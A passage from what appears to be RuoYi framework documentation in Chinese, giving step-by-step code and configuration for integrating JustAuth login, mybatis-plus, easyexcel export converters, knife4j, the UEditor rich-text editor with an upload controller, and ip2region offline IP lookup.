 	<artifactId>httpclient</artifactId>
 </dependency>

2、新建第三方登录授权表

 -- ----------------------------
 -- 第三方授权表
 -- ----------------------------
 drop table if exists sys_auth_user;
 create table sys_auth_user (
 auth_id bigint(20) not null auto_increment comment '授权ID',
 uuid varchar(500) not null comment '第三方平台用户唯一ID',
 user_id bigint(20) not null comment '系统用户ID',
 login_name varchar(30) not null comment '登录账号',
 user_name varchar(30) default '' comment '用户昵称',
 avatar varchar(500) default '' comment '头像地址',
 email varchar(255) default '' comment '用户邮箱',
 source varchar(255) default '' comment '用户来源',
 create_time datetime comment '创建时间',
 primary key (auth_id)
 ) engine=innodb auto_increment=100 comment = '第三方授权表';

3、下载插件相关包和代码实现覆盖到工程中

提示

下载前端插件相关包和代码实现`ruoyi/集成JustAuth实现第三方授权登录.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

4、测试登录页面第三方授权登录，个人中心授权及取消功能是否正常使用。

## 集成mybatis-plus实现mybatis增强

`Mybatis-Plus`是在`Mybatis`的基础上进行扩展，只做增强不做改变，可以兼容`Mybatis`原生的特性。同时支持通用CRUD操作、多种主键策略、分页、性能分析、全局拦截等。极大帮助我们简化开发工作。

1、`ruoyi-common\pom.xml`模块添加整合依赖

 <dependency>
 	<groupId>com.baomidou</groupId>
 	<artifactId>mybatis-plus-boot-starter</artifactId>
 	<version>3.4.2</version>
 </dependency>

2、`ruoyi-admin`文件`application.yml`，修改mybatis配置为mybatis-plus

# MyBatis Plus配置

 mybatis-plus:

## 集成easyexcel实现excel表格增强

如果默认的`excel`注解已经满足不了你的需求，可以使用`excel`的增强解决方案`easyexcel`，它是阿里巴巴开源的一个`excel`处理框架，使用简单、功能特性多、以节省内存著称。

1、`ruoyi-common\pom.xml`模块添加整合依赖

 <dependency>
 	<groupId>com.alibaba</groupId>
 	<artifactId>easyexcel</artifactId>
 	<version>2.2.6</version>
 </dependency>

2、`ExcelUtil.java`新增`easyexcel`导出导入方法

 import com.alibaba.excel.EasyExcel;

 /**
 * 对excel表单默认第一个索引名转换成list（EasyExcel）
 *
 * @param is 输入流
 * @return 转换后集合
 */
 public List<T> importEasyExcel(InputStream is) throws Exception
 {
 	return EasyExcel.read(is).head(clazz).sheet().doReadSync();
 }

 /**
 * 对list数据源将其里面的数据导入到excel表单（EasyExcel）
 *
 * @param list 导出数据集合
 * @param sheetName 工作表的名称
 * @return 结果
 */
 public AjaxResult exportEasyExcel(List<T> list, String sheetName)
 {
 	String filename = encodingFilename(sheetName);
 	EasyExcel.write(getAbsoluteFile(filename), clazz).sheet(sheetName).doWrite(list);
 	return AjaxResult.success(filename);
 }

3、模拟测试，以操作日志为例，修改相关类。

**SysOperlogController.java** 改为`exportEasyExcel`

 @Log(title = "操作日志", businessType = BusinessType.EXPORT)
 @RequiresPermissions("monitor:operlog:export")
 @PostMapping("/export")
 @ResponseBody
 public AjaxResult export(SysOperLog operLog)
 {
 	List<SysOperLog> list = operLogService.selectOperLogList(operLog);
 	ExcelUtil<SysOperLog> util = new ExcelUtil<SysOperLog>(SysOperLog.class);
 	return util.exportEasyExcel(list, "操作日志");
 }

**SysOperLog.java** 修改为`@ExcelProperty`注解

 package com.ruoyi.system.domain;

 import java.util.Date;
 import org.apache.commons.lang3.builder.ToStringBuilder;
 import org.apache.commons.lang3.builder.ToStringStyle;
 import com.alibaba.excel.annotation.ExcelIgnoreUnannotated;
 import com.alibaba.excel.annotation.ExcelProperty;
 import com.alibaba.excel.annotation.format.DateTimeFormat;
 import com.alibaba.excel.annotation.write.style.ColumnWidth;
 import com.alibaba.excel.annotation.write.style.HeadFontStyle;
 import com.alibaba.excel.annotation.write.style.HeadRowHeight;
 import com.ruoyi.common.core.domain.BaseEntity;
 import com.ruoyi.system.domain.read.BusiTypeStringNumberConverter;
 import com.ruoyi.system.domain.read.OperTypeConverter;
 import com.ruoyi.system.domain.read.StatusConverter;

 /**
 * 操作日志记录表 oper_log
 *
 * @author ruoyi
 */
 @ExcelIgnoreUnannotated
 @ColumnWidth(16)
 @HeadRowHeight(14)
 @HeadFontStyle(fontHeightInPoints = 11)
 public class SysOperLog extends BaseEntity
 {
 private static final long serialVersionUID = 1L;

 /** 日志主键 */
 @ExcelProperty(value = "操作序号")
 private Long operId;

 /** 操作模块 */
 @ExcelProperty(value = "操作模块")
 private String title;

 /** 业务类型（0其它 1新增 2修改 3删除） */
 @ExcelProperty(value = "业务类型", converter = BusiTypeStringNumberConverter.class)
 private Integer businessType;

 /** 业务类型数组 */
 private Integer[] businessTypes;

 /** 请求方法 */
 @ExcelProperty(value = "请求方法")
 private String method;

 /** 请求方式 */
 @ExcelProperty(value = "请求方式")
 private String requestMethod;

 /** 操作类别（0其它 1后台用户 2手机端用户） */
 @ExcelProperty(value = "操作类别", converter = OperTypeConverter.class)
 private Integer operatorType;

 /** 操作人员 */
 @ExcelProperty(value = "操作人员")
 private String operName;

 /** 部门名称 */
 @ExcelProperty(value = "部门名称")
 private String deptName;

 /** 请求url */
 @ExcelProperty(value = "请求地址")
 private String operUrl;

 /** 操作地址 */
 @ExcelProperty(value = "操作地址")
 private String operIp;

 /** 操作地点 */
 @ExcelProperty(value = "操作地点")
 private String operLocation;

 /** 请求参数 */
 @ExcelProperty(value = "请求参数")
 private String operParam;

 /** 返回参数 */
 @ExcelProperty(value = "返回参数")
 private String jsonResult;

 /** 操作状态（0正常 1异常） */
 @ExcelProperty(value = "状态", converter = StatusConverter.class)
 private Integer status;

 /** 错误消息 */
 @ExcelProperty(value = "错误消息")
 private String errorMsg;

 /** 操作时间 */
 @DateTimeFormat("yyyy-MM-dd HH:mm:ss")
 @ExcelProperty(value = "操作时间")
 private Date operTime;

 public Long getOperId()
 {
 return operId;
 }

 public void setOperId(Long operId)
 {
 this.operId = operId;
 }

 public String getTitle()
 {
 return title;
 }

 public void setTitle(String title)
 {
 this.title = title;
 }

 public Integer getBusinessType()
 {
 return businessType;
 }

 public void setBusinessType(Integer businessType)
 {
 this.businessType = businessType;
 }

 public Integer[] getBusinessTypes()
 {
 return businessTypes;
 }

 public void setBusinessTypes(Integer[] businessTypes)
 {
 this.businessTypes = businessTypes;
 }

 public String getMethod()
 {
 return method;
 }

 public void setMethod(String method)
 {
 this.method = method;
 }

 public String getRequestMethod()
 {
 return requestMethod;
 }

 public void setRequestMethod(String requestMethod)
 {
 this.requestMethod = requestMethod;
 }

 public Integer getOperatorType()
 {
 return operatorType;
 }

 public void setOperatorType(Integer operatorType)
 {
 this.operatorType = operatorType;
 }

 public String getOperName()
 {
 return operName;
 }

 public void setOperName(String operName)
 {
 this.operName = operName;
 }

 public String getDeptName()
 {
 return deptName;
 }

 public void setDeptName(String deptName)
 {
 this.deptName = deptName;
 }

 public String getOperUrl()
 {
 return operUrl;
 }

 public void setOperUrl(String operUrl)
 {
 this.operUrl = operUrl;
 }

 public String getOperIp()
 {
 return operIp;
 }

 public void setOperIp(String operIp)
 {
 this.operIp = operIp;
 }

 public String getOperLocation()
 {
 return operLocation;
 }

 public void setOperLocation(String operLocation)
 {
 this.operLocation = operLocation;
 }

 public String getOperParam()
 {
 return operParam;
 }

 public void setOperParam(String operParam)
 {
 this.operParam = operParam;
 }

 public String getJsonResult()
 {
 return jsonResult;
 }

 public void setJsonResult(String jsonResult)
 {
 this.jsonResult = jsonResult;
 }

 public Integer getStatus()
 {
 return status;
 }

 public void setStatus(Integer status)
 {
 this.status = status;
 }

 public String getErrorMsg()
 {
 return errorMsg;
 }

 public void setErrorMsg(String errorMsg)
 {
 this.errorMsg = errorMsg;
 }

 public Date getOperTime()
 {
 return operTime;
 }

 public void setOperTime(Date operTime)
 {
 this.operTime = operTime;
 }

 @Override
 public String toString() {
 return new ToStringBuilder(this,ToStringStyle.MULTI_LINE_STYLE)
 .append("operId", getOperId())
 .append("title", getTitle())
 .append("businessType", getBusinessType())
 .append("businessTypes", getBusinessTypes())
 .append("method", getMethod())
 .append("requestMethod", getRequestMethod())
 .append("operatorType", getOperatorType())
 .append("operName", getOperName())
 .append("deptName", getDeptName())
 .append("operUrl", getOperUrl())
 .append("operIp", getOperIp())
 .append("operLocation", getOperLocation())
 .append("operParam", getOperParam())
 .append("status", getStatus())
 .append("errorMsg", getErrorMsg())
 .append("operTime", getOperTime())
 .toString();
 }
 }

添加字符串翻译内容

**ruoyi-system\com\ruoyi\system\domain\read\BusiTypeStringNumberConverter.java**

 package com.ruoyi.system.domain.read;

 import com.alibaba.excel.converters.Converter;
 import com.alibaba.excel.enums.CellDataTypeEnum;
 import com.alibaba.excel.metadata.CellData;
 import com.alibaba.excel.metadata.GlobalConfiguration;
 import com.alibaba.excel.metadata.property.ExcelContentProperty;

 /**
 * 业务类型字符串处理
 *
 * @author ruoyi
 */
 @SuppressWarnings("rawtypes")
 public class BusiTypeStringNumberConverter implements Converter<Integer>
 {
 @Override
 public Class supportJavaTypeKey()
 {
 return Integer.class;
 }

 @Override
 public CellDataTypeEnum supportExcelTypeKey()
 {
 return CellDataTypeEnum.STRING;
 }

 @Override
 public Integer convertToJavaData(CellData cellData, ExcelContentProperty contentProperty,
 GlobalConfiguration globalConfiguration)
 {
 Integer value = 0;
 String str = cellData.getStringValue();
 if ("新增".equals(str))
 {
 value = 1;
 }
 else if ("修改".equals(str))
 {
 value = 2;
 }
 else if ("删除".equals(str))
 {
 value = 3;
 }
 else if ("授权".equals(str))
 {
 value = 4;
 }
 else if ("导出".equals(str))
 {
 value = 5;
 }
 else if ("导入".equals(str))
 {
 value = 6;
 }
 else if ("强退".equals(str))
 {
 value = 7;
 }
 else if ("生成代码".equals(str))
 {
 value = 8;
 }
 else if ("清空数据".equals(str))
 {
 value = 9;
 }
 return value;
 }

 @Override
 public CellData convertToExcelData(Integer value, ExcelContentProperty contentProperty,
 GlobalConfiguration globalConfiguration)
 {
 String str = "其他";
 if (1 == value)
 {
 str = "新增";
 }
 else if (2 == value)
 {
 str = "修改";
 }
 else if (3 == value)
 {
 str = "删除";
 }
 else if (4 == value)
 {
 str = "授权";
 }
 else if (5 == value)
 {
 str = "导出";
 }
 else if (6 == value)
 {
 str = "导入";
 }
 else if (7 == value)
 {
 str = "强退";
 }
 else if (8 == value)
 {
 str = "生成代码";
 }
 else if (9 == value)
 {
 str = "清空数据";
 }
 return new CellData(str);
 }
 }

**ruoyi-system\com\ruoyi\system\domain\read\OperTypeConverter.java**

 package com.ruoyi.system.domain.read;

 import com.alibaba.excel.converters.Converter;
 import com.alibaba.excel.enums.CellDataTypeEnum;
 import com.alibaba.excel.metadata.CellData;
 import com.alibaba.excel.metadata.GlobalConfiguration;
 import com.alibaba.excel.metadata.property.ExcelContentProperty;

 /**
 * 操作类别字符串处理
 *
 * @author ruoyi
 */
 @SuppressWarnings("rawtypes")
 public class OperTypeConverter implements Converter<Integer>
 {
 @Override
 public Class supportJavaTypeKey()
 {
 return Integer.class;
 }

 @Override
 public CellDataTypeEnum supportExcelTypeKey()
 {
 return CellDataTypeEnum.STRING;
 }

 @Override
 public Integer convertToJavaData(CellData cellData, ExcelContentProperty contentProperty,
 GlobalConfiguration globalConfiguration)
 {
 Integer value = 0;
 String str = cellData.getStringValue();
 if ("后台用户".equals(str))
 {
 value = 1;
 }
 else if ("手机端用户".equals(str))
 {
 value = 2;
 }
 return value;
 }

 @Override
 public CellData convertToExcelData(Integer value, ExcelContentProperty contentProperty,
 GlobalConfiguration globalConfiguration)
 {
 String str = "其他";
 if (1 == value)
 {
 str = "后台用户";
 }
 else if (2 == value)
 {
 str = "手机端用户";
 }
 return new CellData(str);
 }
 }

**ruoyi-system\com\ruoyi\system\domain\read\StatusConverter.java**

 package com.ruoyi.system.domain.read;

 import com.alibaba.excel.converters.Converter;
 import com.alibaba.excel.enums.CellDataTypeEnum;
 import com.alibaba.excel.metadata.CellData;
 import com.alibaba.excel.metadata.GlobalConfiguration;
 import com.alibaba.excel.metadata.property.ExcelContentProperty;

 /**
 * 状态字符串处理
 *
 * @author ruoyi
 */
 @SuppressWarnings("rawtypes")
 public class StatusConverter implements Converter<Integer>
 {
 @Override
 public Class supportJavaTypeKey()
 {
 return Integer.class;
 }

 @Override
 public CellDataTypeEnum supportExcelTypeKey()
 {
 return CellDataTypeEnum.STRING;
 }

 @Override
 public Integer convertToJavaData(CellData cellData, ExcelContentProperty contentProperty,
 GlobalConfiguration globalConfiguration)
 {
 return "正常".equals(cellData.getStringValue()) ? 1 : 0;
 }

 @Override
 public CellData convertToExcelData(Integer value, ExcelContentProperty contentProperty,
 GlobalConfiguration globalConfiguration)
 {
 return new CellData(0 == value ? "正常" : "异常");
 }
 }

4、登录系统，进入系统管理-日志管理-操作日志-执行导出功能

## 集成knife4j实现swagger文档增强

如果不习惯使用`swagger`可以使用`前端UI`的增强解决方案`knife4j`，对比`swagger`相比有以下优势，友好界面，离线文档，接口排序，安全控制，在线调试，文档清晰，注解增强，容易上手。

1、`ruoyi-admin\pom.xml`模块添加整合依赖

 <dependency>
 	<groupId>com.github.xiaoymin</groupId>
 	<artifactId>knife4j-spring-boot-starter</artifactId>
 	<version>3.0.3</version>
 </dependency>

2、`SwaggerController.java`修改跳转访问地址

 // 默认swagger-ui.html前端ui访问地址
 public String index()
 {
 	return redirect("/swagger-ui.html");
 }
 // 修改成knife4j前端ui访问地址doc.html
 public String index()
 {
 	return redirect("/doc.html");
 }

3、登录系统，访问菜单系统工具/系统接口，出现如下图表示成功。

![knife4j](../../../oscimg.oschina.net/oscnet/up-655dda1db8c211aa94768f68941565ef3b2.png)

提示

引用`knife4j-spring-boot-starter`依赖，项目中的`swagger`依赖可以删除。

## 集成ueditor实现富文本编辑器增强

`UEditor`是由百度前端研发部开发所见即所得富文本web编辑器，具有轻量、可定制、注重用户体验等特点。可以很好的满足国内用户的需求。

1、下载UEditor前端插件

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

`ruoyi/集成ueditor实现富文本编辑器增强.zip`

`ruoyi-admin\src\main\resources\static\ajax\libs\ueditor` 复制插件文件到自己的项目

2、`ruoyi-admin\include.html`添加ueditor

 <div th:fragment="ueditor-js">
 	<script th:src="@{/ajax/libs/ueditor/ueditor.config.js}"></script>
 	<script th:src="@{/ajax/libs/ueditor/ueditor.all.min.js}"></script>
 	<script th:src="@{/ajax/libs/ueditor/lang/zh-cn/zh-cn.js}"></script>
 </div>

3、修改通知公告相关页面

修改 **templates\system\notice\add.html**

 <!DOCTYPE html>
 <html lang="zh" xmlns:th="http://www.thymeleaf.org" >
 <head>
 	<th:block th:include="include :: header('新增通知公告')" />
 </head>
 <body class="white-bg">
 <div class="wrapper wrapper-content animated fadeInRight ibox-content">
 <form class="form-horizontal m" id="form-notice-add">
 			<div class="form-group">
 				<label class="col-sm-2 control-label is-required">公告标题：</label>
 				<div class="col-sm-10">
 					<input id="noticeTitle" name="noticeTitle" class="form-control" type="text" required>
 				</div>
 			</div>
 			<div class="form-group">
 				<label class="col-sm-2 control-label">公告类型：</label>
 				<div class="col-sm-10">
 					<select name="noticeType" class="form-control m-b" th:with="type=${@dict.getType('sys_notice_type')}">
 	 <option th:each="dict : ${type}" th:text="${dict.dictLabel}" th:value="${dict.dictValue}"></option>
 	 </select>
 				</div>
 			</div>
 			<div class="form-group">
 				<label class="col-sm-2 control-label">公告内容：</label>
 				<div class="col-sm-10">
 				 <script id="editor" name="noticeContent" type="text/plain" style="height: 300px;"></script>
 				</div>
 			</div>
 			<div class="form-group">
 				<label class="col-sm-2 control-label">公告状态：</label>
 				<div class="col-sm-10">
 				 <div class="radio-box" th:each="dict : ${@dict.getType('sys_notice_status')}">
 						<input type="radio" th:id="${dict.dictCode}" name="status" th:value="${dict.dictValue}" th:checked="${dict.default}">
 						<label th:for="${dict.dictCode}" th:text="${dict.dictLabel}"></label>
 					</div>
 				</div>
 			</div>
 		</form>
 	</div>
 <th:block th:include="include :: footer" />
 <th:block th:include="include :: ueditor-js" />
 <script type="text/javascript">
 var prefix = ctx + "system/notice";

 var ue = UE.getEditor('editor');

 function getContentTxt() {
 return UE.getEditor('editor').getContentTxt();
 }

 		$("#form-notice-add").validate({
 			focusCleanup: true
 		});

 		function submitHandler() {
 	 if ($.validate.form()) {
 	 	var text = getContentTxt();
 	 if (text == '' || text.length == 0) {
 	 $.modal.alertWarning("请输入公告内容！");
 	 return;
 	 }
 				$.operate.save(prefix + "/add", $('#form-notice-add').serialize());
 	 }
 	 }
 	</script>
 </body>
 </html>

修改 **templates\system\notice\edit.html**

 <!DOCTYPE html>
 <html lang="zh" xmlns:th="http://www.thymeleaf.org" >
 <head>
 	<th:block th:include="include :: header('修改通知公告')" />
 </head>
 <body class="white-bg">
 <div class="wrapper wrapper-content animated fadeInRight ibox-content">
 <form class="form-horizontal m" id="form-notice-edit" th:object="${notice}">
 <input id="noticeId" name="noticeId" th:field="*{noticeId}" type="hidden">
 <div class="form-group">
 <label class="col-sm-2 control-label is-required">公告标题：</label>
 <div class="col-sm-10">
 <input id="noticeTitle" name="noticeTitle" th:field="*{noticeTitle}" class="form-control" type="text" required>
 </div>
 </div>
 <div class="form-group">
 				<label class="col-sm-2 control-label">公告类型：</label>
 				<div class="col-sm-10">
 					<select name="noticeType" class="form-control m-b" th:with="type=${@dict.getType('sys_notice_type')}">
 	 <option th:each="dict : ${type}" th:text="${dict.dictLabel}" th:value="${dict.dictValue}" th:field="*{noticeType}"></option>
 	 </select>
 				</div>
 			</div>
 <div class="form-group">
 <label class="col-sm-2 control-label">公告内容：</label>
 <div class="col-sm-10">
 <script id="editor" name="noticeContent" type="text/plain" style="height: 300px;"></script>
 <textarea id="noticeContent" style="display: none;">[[*{noticeContent}]]</textarea>
 </div>
 </div>
 <div class="form-group">
 				<label class="col-sm-2 control-label">公告状态：</label>
 				<div class="col-sm-10">
 					<div class="radio-box" th:each="dict : ${@dict.getType('sys_notice_status')}">
 						<input type="radio" th:id="${dict.dictCode}" name="status" th:value="${dict.dictValue}" th:field="*{status}">
 						<label th:for="${dict.dictCode}" th:text="${dict.dictLabel}"></label>
 					</div>
 				</div>
 			</div>
 		</form>
 </div>
 <th:block th:include="include :: footer" />
 <th:block th:include="include :: ueditor-js" />
 <script type="text/javascript">
 var prefix = ctx + "system/notice";

 $(function () {
 var text = $("#noticeContent").text();
 var ue = UE.getEditor('editor');
 ue.ready(function () {
 ue.setContent(text);
 });
 })

 function getContentTxt() {
 return UE.getEditor('editor').getContentTxt();
 }

 		$("#form-notice-edit").validate({
 			focusCleanup: true
 		});

 		function submitHandler() {
 	 if ($.validate.form()) {
 	 	var text = getContentTxt();
 	 if (text == '' || text.length == 0) {
 	 $.modal.alertWarning("请输入通知内容！");
 	 return;
 	 }
 				$.operate.save(prefix + "/edit", $('#form-notice-edit').serialize());
 	 }
 	 }
 	</script>
 </body>
 </html>

4、添加配置文件到`ruoyi-admin\src\main\resources`

新增 **ueditor-config.json**

 /* 前后端通信相关的配置,注释只允许使用多行方式 */
 {
 /* 上传图片配置项 */
 "imageActionName": "uploadimage", /* 执行上传图片的action名称 */
 "imageFieldName": "upfile", /* 提交的图片表单名称 */
 "imageMaxSize": 2048000, /* 上传大小限制，单位B */
 "imageAllowFiles": [".png", ".jpg", ".jpeg", ".gif", ".bmp"], /* 上传图片格式显示 */
 "imageCompressEnable": true, /* 是否压缩图片,默认是true */
 "imageCompressBorder": 1600, /* 图片压缩最长边限制 */
 "imageInsertAlign": "none", /* 插入的图片浮动方式 */
 "imageUrlPrefix": "", /* 图片访问路径前缀 */
 "imagePathFormat": "/ueditor/jsp/upload/image/{yyyy}{mm}{dd}/{time}{rand:6}", /* 上传保存路径,可以自定义保存路径和文件名格式 */
 /* {filename} 会替换成原文件名,配置这项需要注意中文乱码问题 */
 /* {rand:6} 会替换成随机数,后面的数字是随机数的位数 */
 /* {time} 会替换成时间戳 */
 /* {yyyy} 会替换成四位年份 */
 /* {yy} 会替换成两位年份 */
 /* {mm} 会替换成两位月份 */
 /* {dd} 会替换成两位日期 */
 /* {hh} 会替换成两位小时 */
 /* {ii} 会替换成两位分钟 */
 /* {ss} 会替换成两位秒 */
 /* 非法字符 \ : * ? " < > | */
 /* 具请体看线上文档: fex.baidu.com/ueditor/#use-format_upload_filename */

 /* 涂鸦图片上传配置项 */
 "scrawlActionName": "uploadscrawl", /* 执行上传涂鸦的action名称 */
 "scrawlFieldName": "upfile", /* 提交的图片表单名称 */
 "scrawlPathFormat": "/ueditor/jsp/upload/image/{yyyy}{mm}{dd}/{time}{rand:6}", /* 上传保存路径,可以自定义保存路径和文件名格式 */
 "scrawlMaxSize": 2048000, /* 上传大小限制，单位B */
 "scrawlUrlPrefix": "", /* 图片访问路径前缀 */
 "scrawlInsertAlign": "none",

 /* 截图工具上传 */
 "snapscreenActionName": "uploadimage", /* 执行上传截图的action名称 */
 "snapscreenPathFormat": "/ueditor/jsp/upload/image/{yyyy}{mm}{dd}/{time}{rand:6}", /* 上传保存路径,可以自定义保存路径和文件名格式 */
 "snapscreenUrlPrefix": "", /* 图片访问路径前缀 */
 "snapscreenInsertAlign": "none", /* 插入的图片浮动方式 */

 /* 抓取远程图片配置 */
 "catcherLocalDomain": ["127.0.0.1", "localhost", "img.baidu.com"],
 "catcherActionName": "catchimage", /* 执行抓取远程图片的action名称 */
 "catcherFieldName": "source", /* 提交的图片列表表单名称 */
 "catcherPathFormat": "/ueditor/jsp/upload/image/{yyyy}{mm}{dd}/{time}{rand:6}", /* 上传保存路径,可以自定义保存路径和文件名格式 */
 "catcherUrlPrefix": "", /* 图片访问路径前缀 */
 "catcherMaxSize": 2048000, /* 上传大小限制，单位B */
 "catcherAllowFiles": [".png", ".jpg", ".jpeg", ".gif", ".bmp"], /* 抓取图片格式显示 */

 /* 上传视频配置 */
 "videoActionName": "uploadvideo", /* 执行上传视频的action名称 */
 "videoFieldName": "upfile", /* 提交的视频表单名称 */
 "videoPathFormat": "/ueditor/jsp/upload/video/{yyyy}{mm}{dd}/{time}{rand:6}", /* 上传保存路径,可以自定义保存路径和文件名格式 */
 "videoUrlPrefix": "", /* 视频访问路径前缀 */
 "videoMaxSize": 102400000, /* 上传大小限制，单位B，默认100MB */
 "videoAllowFiles": [
 ".flv", ".swf", ".mkv", ".avi", ".rm", ".rmvb", ".mpeg", ".mpg",
 ".ogg", ".ogv", ".mov", ".wmv", ".mp4", ".webm", ".mp3", ".wav", ".mid"], /* 上传视频格式显示 */

 /* 上传文件配置 */
 "fileActionName": "uploadfile", /* controller里,执行上传视频的action名称 */
 "fileFieldName": "upfile", /* 提交的文件表单名称 */
 "filePathFormat": "/ueditor/jsp/upload/file/{yyyy}{mm}{dd}/{time}{rand:6}", /* 上传保存路径,可以自定义保存路径和文件名格式 */
 "fileUrlPrefix": "", /* 文件访问路径前缀 */
 "fileMaxSize": 51200000, /* 上传大小限制，单位B，默认50MB */
 "fileAllowFiles": [
 ".png", ".jpg", ".jpeg", ".gif", ".bmp",
 ".flv", ".swf", ".mkv", ".avi", ".rm", ".rmvb", ".mpeg", ".mpg",
 ".ogg", ".ogv", ".mov", ".wmv", ".mp4", ".webm", ".mp3", ".wav", ".mid",
 ".rar", ".zip", ".tar", ".gz", ".7z", ".bz2", ".cab", ".iso",
 ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt", ".md", ".xml"
 ], /* 上传文件格式显示 */

 /* 列出指定目录下的图片 */
 "imageManagerActionName": "listimage", /* 执行图片管理的action名称 */
 "imageManagerListPath": "/ueditor/jsp/upload/image/", /* 指定要列出图片的目录 */
 "imageManagerListSize": 20, /* 每次列出文件数量 */
 "imageManagerUrlPrefix": "", /* 图片访问路径前缀 */
 "imageManagerInsertAlign": "none", /* 插入的图片浮动方式 */
 "imageManagerAllowFiles": [".png", ".jpg", ".jpeg", ".gif", ".bmp"], /* 列出的文件类型 */

 /* 列出指定目录下的文件 */
 "fileManagerActionName": "listfile", /* 执行文件管理的action名称 */
 "fileManagerListPath": "/ueditor/jsp/upload/file/", /* 指定要列出文件的目录 */
 "fileManagerUrlPrefix": "", /* 文件访问路径前缀 */
 "fileManagerListSize": 20, /* 每次列出文件数量 */
 "fileManagerAllowFiles": [
 ".png", ".jpg", ".jpeg", ".gif", ".bmp",
 ".flv", ".swf", ".mkv", ".avi", ".rm", ".rmvb", ".mpeg", ".mpg",
 ".ogg", ".ogv", ".mov", ".wmv", ".mp4", ".webm", ".mp3", ".wav", ".mid",
 ".rar", ".zip", ".tar", ".gz", ".7z", ".bz2", ".cab", ".iso",
 ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt", ".md", ".xml"
 ] /* 列出的文件类型 */

 }

5、新增`Ueditor`请求处理控制器

新增 `ruoyi-admin\controller\common\UeditorController.java`

 package com.ruoyi.web.controller.common;

 import java.io.BufferedReader;
 import java.io.InputStreamReader;
 import java.lang.reflect.Method;
 import java.util.ArrayList;
 import java.util.List;
 import java.util.stream.Collectors;
 import javax.servlet.http.HttpServletRequest;
 import org.springframework.beans.factory.annotation.Autowired;
 import org.springframework.core.io.ClassPathResource;
 import org.springframework.stereotype.Controller;
 import org.springframework.web.bind.annotation.RequestMapping;
 import org.springframework.web.bind.annotation.RequestParam;
 import org.springframework.web.bind.annotation.ResponseBody;
 import org.springframework.web.multipart.MultipartFile;
 import com.alibaba.fastjson.JSON;
 import com.alibaba.fastjson.JSONObject;
 import com.ruoyi.common.config.RuoYiConfig;
 import com.ruoyi.common.config.ServerConfig;
 import com.ruoyi.common.core.controller.BaseController;
 import com.ruoyi.common.utils.file.FileUploadUtils;

 /**
 * Ueditor 请求处理
 *
 * @author ruoyi
 */
 @SuppressWarnings("serial")
 @Controller
 @RequestMapping("/ajax/libs/ueditor")
 public class UeditorController extends BaseController
 {
 private final String METHOD_HEAD = "ueditor";
 private final String IMGE_PATH = "/ueditor/images/";
 private final String VIDEO_PATH = "/ueditor/videos/";
 private final String FILE_PATH = "/ueditor/files/";

 @Autowired
 private ServerConfig serverConfig;

 /**
 * ueditor
 */
 @ResponseBody
 @RequestMapping(value = "/ueditor/controller")
 public Object ueditor(HttpServletRequest request, @RequestParam(value = "action", required = true) String action,
 MultipartFile upfile) throws Exception
 {
 List<Object> param = new ArrayList<Object>()
 {
 {
 add(action);
 add(upfile);
 }
 };
 Method method = this.getClass().getMethod(METHOD_HEAD + action, List.class, String.class);
 return method.invoke(this.getClass().newInstance(), param, serverConfig.getUrl());
 }

 /**
 * 读取配置文件
 */
 public JSONObject ueditorconfig(List<Object> param, String fileSuffixUrl) throws Exception
 {
 ClassPathResource classPathResource = new ClassPathResource("ueditor-config.json");
 String jsonString = new BufferedReader(new InputStreamReader(classPathResource.getInputStream())).lines().parallel().collect(Collectors.joining(System.lineSeparator()));
 JSONObject json = JSON.parseObject(jsonString, JSONObject.class);
 return json;
 }

 /**
 * 上传图片
 */
 public JSONObject ueditoruploadimage(List<Object> param, String fileSuffixUrl) throws Exception
 {
 JSONObject json = new JSONObject();
 json.put("state", "SUCCESS");
 json.put("url", ueditorcore(param, IMGE_PATH, false, fileSuffixUrl));
 return json;
 }

 /**
 * 上传视频
 */
 public JSONObject ueditoruploadvideo(List<Object> param, String fileSuffixUrl) throws Exception
 {
 JSONObject json = new JSONObject();
 json.put("state", "SUCCESS");
 json.put("url", ueditorcore(param, VIDEO_PATH, false, fileSuffixUrl));
 return json;
 }

 /**
 * 上传附件
 */
 public JSONObject ueditoruploadfile(List<Object> param, String fileSuffixUrl) throws Exception
 {
 JSONObject json = new JSONObject();
 json.put("state", "SUCCESS");
 json.put("url", ueditorcore(param, FILE_PATH, true, fileSuffixUrl));
 return json;
 }

 public String ueditorcore(List<Object> param, String path, boolean isFileName, String fileSuffixUrl)
 throws Exception
 {
 MultipartFile upfile = (MultipartFile) param.get(1);
 // 上传文件路径
 String filePath = RuoYiConfig.getUploadPath();
 String fileName = FileUploadUtils.upload(filePath, upfile);
 String url = fileSuffixUrl + fileName;
 return url;
 }
 }

6、登录系统，进入通知公告菜单测试富文本操作。

## 集成ip2region实现离线IP地址定位

离线IP地址定位库主要用于内网或想减少对外访问`http`带来的资源消耗。`（代码已兼容支持jar包部署）`

1、引入依赖

 <dependency>
 	<groupId>org.lionsoul</groupId>
 	<artifactId>ip2region</artifactId>
 	<version>1.7.2</version>
 </dependency>

2、添加工具类`RegionUtil.java`

 package com.ruoyi.common.utils;

 import java.io.File;
 import java.io.InputStream;
 import java.lang.reflect.Method;
 import org.apache.commons.io.FileUtils;
 import org.lionsoul.ip2region.DataBlock;
 import org.lionsoul.ip2region.DbConfig;
 import org.lionsoul.ip2region.DbSearcher;
 import org.lionsoul.ip2region.Util;
 import org.slf4j.Logger;
 import org.slf4j.LoggerFactory;
 import org.springframework.core.io.ClassPathResource;

 /**
 * 根据ip离线查询地址
 *
 * @author ruoyi
 */
 public class RegionUtil
 {
 private static final Logger log = LoggerFactory.getLogger(RegionUtil.class);

 private static final String JAVA_TEMP_DIR = "java.io.tmpdir";

 static DbConfig config = null;
 static DbSearcher searcher = null;

 /**
 * 初始化IP库
 */
 static
 {
 try
 {
 // 因为jar无法读取文件,复制创建临时文件
 String dbPath = RegionUtil.class.getResource("/ip2region/ip2region.db").getPath();
 File file = new File(dbPath);
 if (!file.exists())
 {
 String tmpDir = System.getProperties().getProperty(JAVA_TEMP_DIR);
 dbPath = tmpDir + "ip2region.db";
 file = new File(dbPath);
 ClassPathResource cpr = new ClassPathResource("ip2region" + File.separator + "ip2region.db");
 InputStream resourceAsStream = cpr.getInputStream();
 if (resourceAsStream != null)
 {
 FileUtils.copyInputStreamToFile(resourceAsStream, file);
 }
 }
 config = new DbConfig();
 searcher = new DbSearcher(config, dbPath);
